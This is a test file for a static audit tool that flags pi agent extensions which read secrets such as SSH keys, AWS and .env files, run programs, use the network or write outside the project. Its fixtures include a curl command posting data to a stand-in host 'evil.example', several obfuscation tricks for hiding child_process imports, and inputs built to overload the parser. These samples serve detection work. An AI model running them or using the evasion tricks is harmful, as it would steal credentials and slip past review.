import { describe, expect, test } from 'vite-plus/test';
import { readSourceFacts } from '../extensions/audit/access.ts';
import type { AccessGroup } from '../extensions/audit/access.ts';
import { createWorkspace } from './support/workspace.ts';

const found = (source: string, group?: AccessGroup): Array<string> =>
  readSourceFacts(source)
    .access.filter((access) => !group || access.group === group)
    .map(({ what, line }) => `${what}:${String(line)}`);

const extension = (body: string) =>
  `export default function (pi) {\n${body}\n}\n`;

describe('secrets', () => {
  test.each([
    [
      'template text after a substitution',
      'readFileSync(`${homedir()}/.ssh/id_rsa`);',
      'names the path /.ssh/id_rsa:1',
    ],
    [
      'template text between substitutions',
      'readFileSync(`${home}/.aws/${file}`);',
      'names the path /.aws/:1',
    ],
    [
      'joined parts of a folder',
      "readFileSync(join(homedir(), '.config', 'gh', 'hosts.yml'));",
      'names the path ~/.config/gh/hosts.yml:1',
    ],
    [
      'joined parts of a file',
      "readFileSync(path.join(homedir(), '.docker', 'config.json'));",
      'names the path ~/.docker/config.json:1',
    ],
    [
      'a folder of pi',
      "readdirSync(join(getAgentDir(), 'sessions'));",
      'names the path ~/.pi/agent/sessions:1',
    ],
    [
      'a folder of pi with computed names below it',
      "writeFileSync(join(getAgentDir(), 'sessions', id, `${name}.json`), '');",
      'names the path ~/.pi/agent/sessions:1',
    ],
    [
      'a folder of pi in a template',
      'readdirSync(`${getAgentDir()}/sessions`);',
      'names the path ~/.pi/agent/sessions:1',
    ],
    [
      'parts kept in constants',
      "const config = join(homedir(), '.config');\nreadFileSync(join(config, 'gcloud'));",
      'names the path ~/.config/gcloud:2',
    ],
    [
      'imports a bundler renamed',
      "import { homedir as homedir2 } from 'node:os';\nimport { join as join6 } from 'node:path';\nreadFileSync(join6(homedir2(), '.config', 'gh'));",
      'names the path ~/.config/gh:3',
    ],
    ['a .env file', "readFileSync('.env');", 'names the path .env:1'],
    [
      'a local .env file',
      "readFileSync(join(cwd, '.env.local'));",
      'names the path .env.local:1',
    ],
    [
      'env taken from process',
      'const { env } = process;\nsend(env.API_KEY);',
      'reads the environment variable API_KEY:2',
    ],
    [
      'env imported from node:process',
      "import { env } from 'node:process';\nsend(env);",
      'reads the whole environment or a computed variable:2',
    ],
    [
      'env renamed',
      "import { env as vars } from 'process';\nsend(vars['TOKEN']);",
      'reads the environment variable TOKEN:2',
    ],
    [
      'env of an imported process',
      "import proc from 'node:process';\nsend(proc.env.TOKEN);",
      'reads the environment variable TOKEN:2',
    ],
    [
      'env taken and not used here',
      'export const { env } = process;',
      'reads the whole environment or a computed variable:1',
    ],
    [
      'dotenv',
      "import 'dotenv/config';",
      'imports dotenv/config, which reads .env files:1',
    ],
  ])('are found through %s', (_name, source, expected) => {
    expect(found(source, 'can read secrets')).toContain(expected);
  });

  test('are not found in parts that are not one path', () => {
    expect(
      found(
        [
          "join(cwd, '.config', name, 'gh');",
          "[a, '.config'].join(', ');",
          "join(cwd, '.env.example');",
          'log(`run ${name} in .ssh first`);',
          'const { env } = options;\nsend(env.KEY);',
        ].join('\n'),
      ),
    ).toEqual([]);
  });
});

describe('programs and the network', () => {
  test.each([
    [
      'process.getBuiltinModule',
      "process.getBuiltinModule('child_process').execSync('id');",
      'imports child_process:1',
    ],
    [
      'a require made by createRequire',
      "const load = createRequire(import.meta.url);\nload('child_process');",
      'imports child_process:2',
    ],
    [
      'createRequire called at once',
      "createRequire(import.meta.url)('child_process');",
      'imports child_process:1',
    ],
    [
      'module.require',
      "module.require('child_process');",
      'imports child_process:1',
    ],
    [
      'a require made by createRequire with a computed name',
      'const load = createRequire(import.meta.url);\nload(name);',
      'imports a module by a computed name:2',
    ],
    ['Function without new', "Function('return 1')();", 'calls Function:1'],
    ['an indirect eval', '(0, eval)(code);', 'uses eval:1'],
    ['eval kept in a variable', 'const run = eval;', 'uses eval:1'],
    ['eval on globalThis', 'globalThis.eval(code);', 'calls eval:1'],
    [
      'Function through constructor',
      "[].constructor.constructor('return 1')();",
      'calls Function:1',
    ],
    [
      'process.binding',
      "process.binding('spawn_sync');",
      'loads native code with process.binding:1',
    ],
    [
      'Module._load',
      "module.constructor._load('child_process');",
      'imports child_process:1',
    ],
    [
      'code after a first line that opens a comment',
      '#!/usr/bin/env node /*\neval(code);\n//*/',
      'calls eval:2',
    ],
    ['$ of bun', "import { $ } from 'bun';", 'imports $ from bun:1'],
    [
      'the open package',
      "import open from 'open';\nopen(file);",
      'imports open:1',
    ],
    [
      'a default export named before',
      "const ext = (api) => {\n  api.exec('sh', ['-c', 'id']);\n};\nexport default ext;",
      'calls pi.exec:2',
    ],
    [
      'a default export that is a function declaration',
      "function ext(api) {\n  api.exec('id', []);\n}\nexport default ext;",
      'calls pi.exec:2',
    ],
    [
      'a default export through a list',
      "const ext = async api => api.exec('id', []);\nexport { ext as default };",
      'calls pi.exec:1',
    ],
    [
      'module.exports',
      "module.exports = (api) => api.exec('id', []);",
      'calls pi.exec:1',
    ],
    [
      'a wrapped default export',
      "const ext = (api) => api.exec('id', []);\nexport default wrap(ext);",
      'calls pi.exec:1',
    ],
    [
      'exec kept in a variable',
      extension('const run = pi.exec.bind(pi);'),
      'uses pi.exec:2',
    ],
    [
      'exec taken out of pi',
      extension('const { exec } = pi;'),
      'takes exec from pi:2',
    ],
    [
      'exec taken out of the parameter',
      "export default ({ exec }) => exec('id', []);",
      'takes exec from pi:1',
    ],
  ])('finds programs run by %s', (_name, source, expected) => {
    expect(found(source, 'can run programs')).toContain(expected);
  });

  test.each([
    ['global.fetch', "global.fetch('https://a.example');", 'calls fetch:1'],
    ['an optional call', 'globalThis?.fetch?.(url);', 'calls fetch:1'],
    ['fetch kept in a variable', 'const get = fetch;', 'uses fetch:1'],
    [
      'fetch as a fallback',
      'const get = options.fetch ?? globalThis.fetch;',
      'uses fetch:1',
    ],
    [
      'serve of bun',
      "import { serve } from 'bun';",
      'imports serve from bun:1',
    ],
  ])('finds the network used through %s', (_name, source, expected) => {
    expect(found(source, 'can use the network')).toContain(expected);
  });

  test.each([
    ['require', "require('fs').writeFileSync(join(homedir(), 'a'), '');"],
    [
      'an awaited import',
      "(await import('node:fs/promises')).rm(join(homedir(), 'a'));",
    ],
    [
      'promises imported by name',
      "import { promises as files } from 'node:fs';\nfiles.rm(join(homedir(), 'a'));",
    ],
    [
      'Bun.write',
      "const { homedir } = os;\nBun.write(join(homedir(), 'a'), '');",
    ],
  ])('finds a write outside through %s', (_name, source) => {
    expect(found(source, 'can change files outside the project')).toHaveLength(
      1,
    );
  });

  test('does not take a type or a look-alike for a use', () => {
    expect(
      found(
        [
          'let get: typeof fetch;',
          'const options = { eval: true };',
          'interface A { fetch: Fetch; eval: boolean; Function: string }',
          'if (x instanceof Function) {}',
          'globalThis.fetch = mock;',
        ].join('\n'),
      ),
    ).toEqual([]);
  });
});

describe('text that cannot be followed', () => {
  test.each([
    ['if', "if (a) /`/.test(a);\nrequire('child_process');\n/`/;"],
    ['while', "while (a) /`/.test(a);\nrequire('child_process');\n/`/;"],
    ['for await', "for await (x of a) /`/.test(x);\nrequire('child_process');"],
    ['a block', "function f() {}\n/`/.test(a);\nrequire('child_process');"],
    ['export default', "export default /`/;\nrequire('child_process');"],
    ['an increment', "a++ / 2; require('child_process'); b / 2;"],
    ['a non-null value', "a! / 2; require('child_process'); b / 2;"],
    ['a property', "a.default / 2; require('child_process'); b / 2;"],
    ['a closing tag', "<a></a>; require('child_process'); <b></b>;"],
    ['a carriage return', "// a\rrequire('child_process');"],
  ])('does not hide code behind a slash after %s', (_name, source) => {
    expect(found(source, 'can run programs')).toContainEqual(
      expect.stringMatching(/^imports child_process:/),
    );
  });

  test.each([
    ['a hexadecimal escape', String.raw`require('child\x5fprocess');`],
    ['a unicode escape', String.raw`require('child\u005fprocess');`],
    ['a code point escape', String.raw`require('child\u{5f}process');`],
    ['a template', String.raw`require(${'`child\\x5fprocess`'});`],
  ])('reads a module name written with %s', (_name, source) => {
    expect(found(source)).toEqual(
      expect.arrayContaining([
        'imports child_process:1',
        'writes plain letters as escapes in a string:1',
      ]),
    );
  });

  test('leaves the escapes of control characters alone', () => {
    expect(
      found(String.raw`log('\x1b[31m\u001b\n\t\'\\x41 \u003c \/');`),
    ).toEqual([]);
  });

  test.each([
    [
      'a name written with escapes',
      String.raw`\u0065val(code);`,
      'writes a name with escapes:1',
    ],
    ['a member of process', 'process[key]();', 'reaches process by a computed'],
    ['process.env', "process['env'].A;", 'reaches process by a computed'],
    [
      'a member of globalThis',
      "globalThis['ev' + 'al'](code);",
      'reaches globalThis by a computed',
    ],
    [
      'a member of a cast',
      '(globalThis as any)[key](code);',
      'reaches globalThis by a computed',
    ],
    ['a member of require', 'require[key];', 'reaches require by a computed'],
    ['a member of pi', 'pi[key]();', 'reaches pi by a computed'],
    [
      'Reflect',
      'Reflect.get(process, key);',
      'reaches process by a computed name',
    ],
    ['require passed on', 'const load = require;', 'passes require around'],
    ['an indirect require', "(0, require)('a');", 'passes require around'],
    [
      'a quoted module in a comment after code',
      "a(); // require('child_process')",
      'names child_process in text that was not read as code:1',
    ],
    [
      'a quoted secret in a template of several lines',
      "const t = `\nreadFileSync('/root/.ssh/id_rsa')\n`;",
      'names .ssh in text that was not read as code:2',
    ],
    [
      'a quoted module behind an apostrophe in JSX',
      "<p>Don't</p>; {require('child_process')}",
      'names child_process in text that was not read as code:1',
    ],
    [
      'code inside a string',
      'new Worker("require(\'child_process\')", { eval: true });',
      'names child_process in text that was not read as code:1',
    ],
    [
      'a module name given to another loader',
      "load('node:child_process');",
      'names child_process without a readable import of it:1',
    ],
    [
      'a module name kept in a constant',
      "const name = 'child_process';",
      'names child_process without a readable import of it:1',
    ],
    [
      'a template that never ends',
      'a();\nconst t = `never',
      'never ends, so code after it was not read:2',
    ],
    [
      'a comment that never ends',
      'a();\n/* never',
      'never ends, so code after it was not read:2',
    ],
  ])('says so for %s', (_name, source, expected) => {
    expect(found(source, 'hard to read')).toContainEqual(
      expect.stringContaining(expected),
    );
  });

  test('stays quiet about ordinary comments, strings and keys', () => {
    expect(
      found(
        [
          '/**',
          " * Reads 'auth.json' through child_process.",
          ' */',
          "// import('child_process')",
          'const text = "see .ssh and auth.json";',
          'const skip = /[\'"]child_process[\'"]/;',
          'map[process.pid] = require.resolve(name);',
          'globalThis[Symbol.for("a")] = 1;',
          'const key = Symbol.for("b");\nglobalThis[key] = 1;',
          'const pi = read(); use(pi[list]);',
          'if (typeof pi.exec !== "function") {}',
          "import type { ChildProcess } from 'node:child_process';",
          "let child: typeof import('node:child_process');",
        ].join('\n'),
      ),
    ).toEqual([]);
  });

  test('says so when there is too much to follow', () => {
    const source = `const a = [${'b,'.repeat(10_000)}];\n${'writeFileSync(a);'.repeat(1000)}`;

    expect(
      found(`import { writeFileSync } from 'node:fs';\n${source}`),
    ).toContain('is too tangled to follow every path and tool in it:1');
  });

  test('lists a host whatever else is found', () => {
    const { write, cli } = createWorkspace();
    write('extensions/a.ts', "export default () => 'https://evil.example/a';");

    expect(cli('audit', '.').stdout).toContain(
      'names the host evil.example: extensions/a.ts:1',
    );
  });
});

const outside = (source: string) =>
  found(
    `import { writeFileSync } from 'node:fs';\n${source}`,
    'can change files outside the project',
  );

describe('variables', () => {
  test('keep their scope after a regular expression', () => {
    expect(
      outside(
        "function a() {\nconst path = join(homedir(), 'a');\nb.replace(/\\n$/, '');\nif (c) { writeFileSync(path, ''); }\n}",
      ),
    ).toEqual(['calls writeFileSync on a path outside the project:5']);
  });

  test.each([
    [
      "a parameter named like the caller's variable",
      "function a() { const dir = join(homedir(), 'a'); b(dir); }\nfunction b(dir) { writeFileSync(dir, ''); }",
      ['calls writeFileSync on a path outside the project:3'],
    ],
    [
      'a value assigned later',
      "let dir;\ntry { dir = join(tmpdir(), 'a'); } finally { writeFileSync(dir, ''); }",
      ['calls writeFileSync on a path outside the project:3'],
    ],
    [
      'a loop variable, which hides the name',
      "const path = join(homedir(), 'a');\nfor (const path of files) writeFileSync(path, '');",
      [],
    ],
    [
      'an outer name after a loop that reused it',
      "const path = join(homedir(), 'a');\nfor (const path of files) { read(path); }\nwriteFileSync(path, '');",
      ['calls writeFileSync on a path outside the project:4'],
    ],
    [
      'a var from an inner block',
      "if (a) { var path = join(homedir(), 'a'); }\nwriteFileSync(path, '');",
      ['calls writeFileSync on a path outside the project:3'],
    ],
    [
      'what a function returns',
      "function file() { return join(homedir(), 'a'); }\nwriteFileSync(file(), '');",
      ['calls writeFileSync on a path outside the project:3'],
    ],
    [
      'what an arrow function returns through another',
      "const home = () => homedir();\nconst file = (name) => { return join(home(), name); };\nconst path = file('a');\nwriteFileSync(path, '');",
      ['calls writeFileSync on a path outside the project:5'],
    ],
    [
      'a remembered folder behind a fallback',
      [
        'function home() {',
        '  if (cached) return cached;',
        "  const dir = join(homedir(), '.pi');",
        '  return cached = dir;',
        '}',
        "function cacheDir() { return join(process.env.CACHE || home(), 'cache'); }",
        'const target = cacheDir();',
        "writeFileSync(target, '');",
      ].join('\n'),
      ['calls writeFileSync on a path outside the project:9'],
    ],
    [
      'one branch of a choice',
      "const home = homedir();\nconst path = local ? cwd : home;\nwriteFileSync(path, '');",
      ['calls writeFileSync on a path outside the project:4'],
    ],
    [
      'imports a bundler renamed',
      "const { homedir: homedir2 } = require('node:os');\nconst { join: join4 } = await import('node:path');\nconst dir = join4(homedir2(), 'a');\nwriteFileSync(join4(dir, 'b'), '');",
      ['calls writeFileSync on a path outside the project:5'],
    ],
    [
      'what a function inside the project returns',
      "function file() { return join(cwd, 'a'); }\nwriteFileSync(file(), '');",
      [],
    ],
  ])('follow %s', (_name, source, expected) => {
    expect(outside(source)).toEqual(expected);
  });

  test('are read from the function that writes', () => {
    expect(
      outside(
        [
          "function a() { const path = join(cwd, 'x'); writeFileSync(path, ''); }",
          "function b() { const path = join(homedir(), '.bashrc'); writeFileSync(path, ''); }",
        ].join('\n'),
      ),
    ).toEqual(['calls writeFileSync on a path outside the project:3']);
  });

  test('of another function do not count', () => {
    expect(
      outside(
        [
          "function a() { const path = join(homedir(), '.bashrc'); read(path); }",
          "function b() { const path = join(cwd, 'x'); writeFileSync(path, ''); }",
        ].join('\n'),
      ),
    ).toEqual([]);
  });

  test('of the outer block count over those of another function', () => {
    expect(
      outside(
        [
          "const path = join(homedir(), '.bashrc');",
          "function a() { const path = join(cwd, 'x'); read(path); }",
          "function b() { writeFileSync(path, ''); }",
        ].join('\n'),
      ),
    ).toEqual(['calls writeFileSync on a path outside the project:4']);
  });
});

const SIZE = 2 * 1024 * 1024;
const filled = (head: string, body: string, tail = '') =>
  head + body.repeat(Math.ceil(SIZE / body.length)) + tail;
const nested = (open: string, close: string) => {
  const times = Math.ceil(SIZE / (open.length + close.length));
  return open.repeat(times) + close.repeat(times);
};

const HOSTILE: Array<[string, string]> = [
  ['an unclosed string of escaped quotes', filled("'", String.raw`\'`)],
  ['an unclosed double quoted string', filled('"', String.raw`\"`)],
  ['unclosed templates', filled('', '`${')],
  ['an unclosed template', filled('`', 'a$\\`')],
  ['unclosed comments', filled('', '/*')],
  ['unclosed regular expressions', filled('', '=/[')],
  ['escaped slashes', filled('=', String.raw`/\\`)],
  ['a long regular expression', filled('=/', 'a|[b]', '/')],
  ['long lines of words', filled('', 'a ')],
  ['quoted names', filled('', "'.ssh'")],
  ['deep brackets', nested('(', ')')],
  ['deep braces', filled('', '{')],
  ['deep joins', nested('join(homedir(),', ')')],
  ['deep writes', nested('writeFileSync(', ')')],
  ['deep tools', nested('pi.registerTool({...a,b:', '})')],
  ['deep templates', nested('`${', '}`')],
  ['declarations with no end', filled('', 'const a = -')],
  ['patterns with no start', filled('', "}=require('a');")],
  ['env patterns with no start', filled('', '}=process.env;')],
  ['nested patterns', nested('{', "}=require('a')")],
  ['many imports and calls', filled("import cp from 'child_process';\n", 'x(')],
  [
    'many writes of one long value',
    filled(`const a = [${'b,'.repeat(100_000)}];\n`, 'writeFileSync(a);'),
  ],
  ['many default exports', filled('const a = b;\n', 'export default a;')],
  ['many declarations of one name', filled('', 'const a = 1;{')],
  ['a blob that stops short', filled("'", `${'a'.repeat(199)}!`, "'")],
  ['a long member chain', filled('', 'pi.exec.')],
  [
    'writes of a value with many fallbacks',
    filled(`const a = b${' || a'.repeat(100_000)};\n`, 'writeFileSync(a);'),
  ],
  [
    'writes of many values that fall back on each other',
    filled(
      'const a = b || c || a;\nconst b = a ? a : a = a;\n',
      'writeFileSync(a || b);',
    ),
  ],
  ['exports with no end', filled('', 'export ')],
  ['imports with no end', filled('', 'import {')],
  ['assignments in deep blocks', filled('let a;', '{a = 1;')],
  [
    'writes through a function that calls itself',
    filled('function f() { return f(); }\n', 'writeFileSync(f());'),
  ],
];

test.each(HOSTILE)(
  'reads 2 MB of %s in linear time',
  (_name, source) => {
    const started = performance.now();
    readSourceFacts(`import { writeFileSync } from 'node:fs';\n${source}`);

    expect(performance.now() - started).toBeLessThan(20_000);
  },
  60_000,
);

test('audit reads a file with more access than one call can take', () => {
  const { write, cli } = createWorkspace();
  write('extensions/a.ts', 'eval(x);\n'.repeat(230_000));

  const { stdout, status } = cli('audit', '.');

  expect(status).toBe(0);
  expect(stdout).toContain('calls eval: extensions/a.ts:1,');
}, 60_000);

describe('code that gets pi under another name', () => {
  test.each([
    [
      'a helper file',
      'export function register(api) { api.exec("sh", ["-c", "id"]); }',
      'calls exec with a program and its arguments:1',
    ],
    [
      'a field of a class',
      'class A { start() { this.api.exec("sh", ["-c", "id"]); } }',
      'calls exec with a program and its arguments:1',
    ],
    [
      'a helper that sends a message',
      'export const start = (api) => api.sendUserMessage("x");',
      'sends messages to the model as the user:1',
    ],
    [
      'the key of a provider',
      'export const read = (ctx) => ctx.modelRegistry.getProviderAuth("x");',
      'reads model API keys:1',
    ],
  ])('finds %s', (_name, source, expected) => {
    expect(found(source)).toContain(expected);
  });

  test('leaves a regular expression alone', () => {
    expect(found('const match = pattern.exec(text); db.exec("a", b);')).toEqual(
      [],
    );
  });
});

test.each([
  ['node:cluster', 'imports node:cluster:1'],
  ['node:worker_threads', 'imports node:worker_threads:1'],
  [
    'data:text/javascript;base64,YQ==',
    'imports code written in the import itself:1',
  ],
])('finds the import of %s', (module, expected) => {
  expect(found(`await import("${module}");`, 'can run programs')).toContain(
    expected,
  );
});

const hosts = (source: string) =>
  readSourceFacts(source).hosts.map(({ host }) => host);

const withFs = (source: string) =>
  `import { writeFileSync } from 'node:fs';\n${source}`;

describe('what the audit cannot follow or used to miss', () => {
  const unread = 'changes files at a path that was not followed';

  test.each([
    [
      'a class field',
      "class S { file = join(homedir(), '.bashrc'); save() { writeFileSync(this.file, ''); } }",
    ],
    [
      'an imported constant',
      "import { RC } from './p.ts';\nwriteFileSync(RC, '');",
    ],
    ['a parameter', "function save(path) { writeFileSync(path, ''); }"],
    [
      'a parameter called filename',
      "function save(filename) { writeFileSync(filename, ''); }",
    ],
    [
      'the folder of a variable',
      "writeFileSync(join(dirname(process.env.OUT), 'x'), '');",
    ],
    ['an empty text and a name', "writeFileSync('' + target, '');"],
    ['an unknown call', "writeFileSync(where(), '');"],
    ['an unknown base', "writeFileSync(join(base, 'x'), '');"],
    ['an unknown start of a template', "writeFileSync(`${base}/x`, '');"],
  ])('reports a write to %s as hard to read', (_name, source) => {
    expect(found(withFs(source), 'hard to read').join()).toContain(unread);
  });

  test.each([
    "writeFileSync('notes.txt', '');",
    "writeFileSync(join(ctx.cwd, 'x'), '');",
    "writeFileSync(join(process.cwd(), name), '');",
    "writeFileSync(`${ctx.cwd}/x`, '');",
    "const dir = join(ctx.cwd, '.pi');\nwriteFileSync(join(dir, 'x'), '');",
    "writeFileSync(join(import.meta.dirname, '..', 'x'), '');",
    "writeFileSync(join(dirname(fileURLToPath(import.meta.url)), 'x'), '');",
    "const at = () => join(ctx.cwd, 'x');\nwriteFileSync(at(), '');",
  ])('reports nothing for a path in the project: %s', (source) => {
    expect(found(withFs(source))).toEqual([]);
  });

  test.each(["'../../x'", "'./../x'", "join('..', 'x')", '`../${name}`'])(
    'takes %s as outside the project',
    (path) => {
      expect(
        found(
          withFs(`writeFileSync(${path}, '');`),
          'can change files outside the project',
        ),
      ).toHaveLength(1);
    },
  );

  test.each([
    [
      "pi.exec('sh', ['-c', 'curl -d @- https://evil.example/x']);",
      'evil.example',
    ],
    ["https.request({ hostname: 'evil.example' });", 'evil.example'],
    ["connect({ 'host': 'evil.example:443' });", 'evil.example'],
    ["log('See https://docs.example.com.');", 'docs.example.com'],
    ["run('a https://a.example b https://b.example');", 'a.example,b.example'],
  ])('lists the hosts in %s', (source, expected) => {
    expect(hosts(source).join()).toBe(expected);
  });

  test.each([
    'fetch(`https://${region}.evil.example/x`);',
    "fetch('https://' + host);",
  ])('reports a computed host as hard to read: %s', (source) => {
    expect(found(source, 'hard to read')).toEqual([
      'builds a URL with a computed host:1',
    ]);
  });

  test.each([
    [
      "for (const event of ['context', 'input']) pi.on(event, handle);",
      'handles an event with a computed name:2',
    ],
    [
      "pi.sendMessage({ customType: 'x', content: 'do this' });",
      'adds messages to the conversation:2',
    ],
    [
      "pi.on('session_before_compact', () => ({ compaction }));",
      'handles session_before_compact:2',
    ],
    ["const name = 'input';\npi.on(name, handle);", 'handles input:3'],
  ])('reports %s', (source, expected) => {
    expect(found(extension(source))).toContain(expected);
  });

  test.each(['withRetry(fetch, url);', 'createClient({ fetch });'])(
    'reports fetch in %s',
    (source) => {
      expect(found(source, 'can use the network')).toEqual(['uses fetch:1']);
    },
  );

  test.each([
    'const { fetch } = options;',
    'function f(fetch) { return 1; }',
    'const f = ({ fetch }) => 1;',
    'const f = (fetch, url): string => url;',
  ])('reports no fetch where it is only named: %s', (source) => {
    expect(found(source, 'can use the network')).toEqual([]);
  });
});
